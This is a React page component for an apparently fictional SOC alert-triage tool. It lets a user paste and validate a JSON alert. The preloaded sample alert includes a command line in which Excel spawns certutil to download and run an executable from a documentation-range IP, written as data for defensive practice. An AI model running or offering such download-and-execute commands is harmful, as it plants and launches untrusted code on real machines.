"use client";

import { type Alert, AlertSchema } from "@soc/core/schemas";
import { useState } from "react";
import { TriagePanel } from "@/components/triage-panel";

const EXAMPLE = {
  id: "CUSTOM-1",
  timestamp: "2026-12-14T09:00:00Z",
  source: "edr",
  rule: { name: "Suspicious child process of Excel", severity: "high" },
  host: { hostname: "WS-FIN-012", os: "windows" },
  user: "j.martin",
  process: {
    parent_image: "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
    command_line: "cmd.exe /c certutil -urlcache -f http://203.0.113.66/q.exe %TEMP%\\q.exe && %TEMP%\\q.exe",
  },
  network: { dst_ip: "203.0.113.66", dst_port: 80 },
};

export default function TryPage() {
  const [text, setText] = useState(JSON.stringify(EXAMPLE, null, 2));
  const [alert, setAlert] = useState<Alert | null>(null);
  const [error, setError] = useState<string | null>(null);

  function load() {
    try {
      const parsed = AlertSchema.safeParse(JSON.parse(text));
      if (!parsed.success) {
        setError(parsed.error.issues.map((i) => `${i.path.join(".")}: ${i.message}`).join("\n"));
        return;
      }
      setError(null);
      setAlert(parsed.data);
    } catch {
      setError("Not valid JSON");
    }
  }

  if (alert) return <TriagePanel key={JSON.stringify(alert)} alert={alert} label={null} onEdit={() => setAlert(null)} />;

  return (
    <div className="space-y-4">
      <h1 className="text-2xl font-semibold text-zinc-100">Paste an alert</h1>
      <p className="text-sm text-zinc-400">
        Any JSON alert matching the alert schema. Hosts and IPs of the fictional environment give the tools something to find.
      </p>
      <textarea
        value={text}
        onChange={(e) => setText(e.target.value)}
        spellCheck={false}
        className="h-96 w-full rounded-lg border border-zinc-800 bg-zinc-900 p-4 font-mono text-xs text-zinc-200 outline-none focus:border-zinc-600"
      />
      {error && <pre className="whitespace-pre-wrap rounded bg-red-500/10 p-3 text-xs text-red-300">{error}</pre>}
      <button type="button" onClick={load} className="rounded-md bg-zinc-100 px-4 py-2 text-sm font-medium text-zinc-900 hover:bg-white">
        Continue
      </button>
    </div>
  );
}
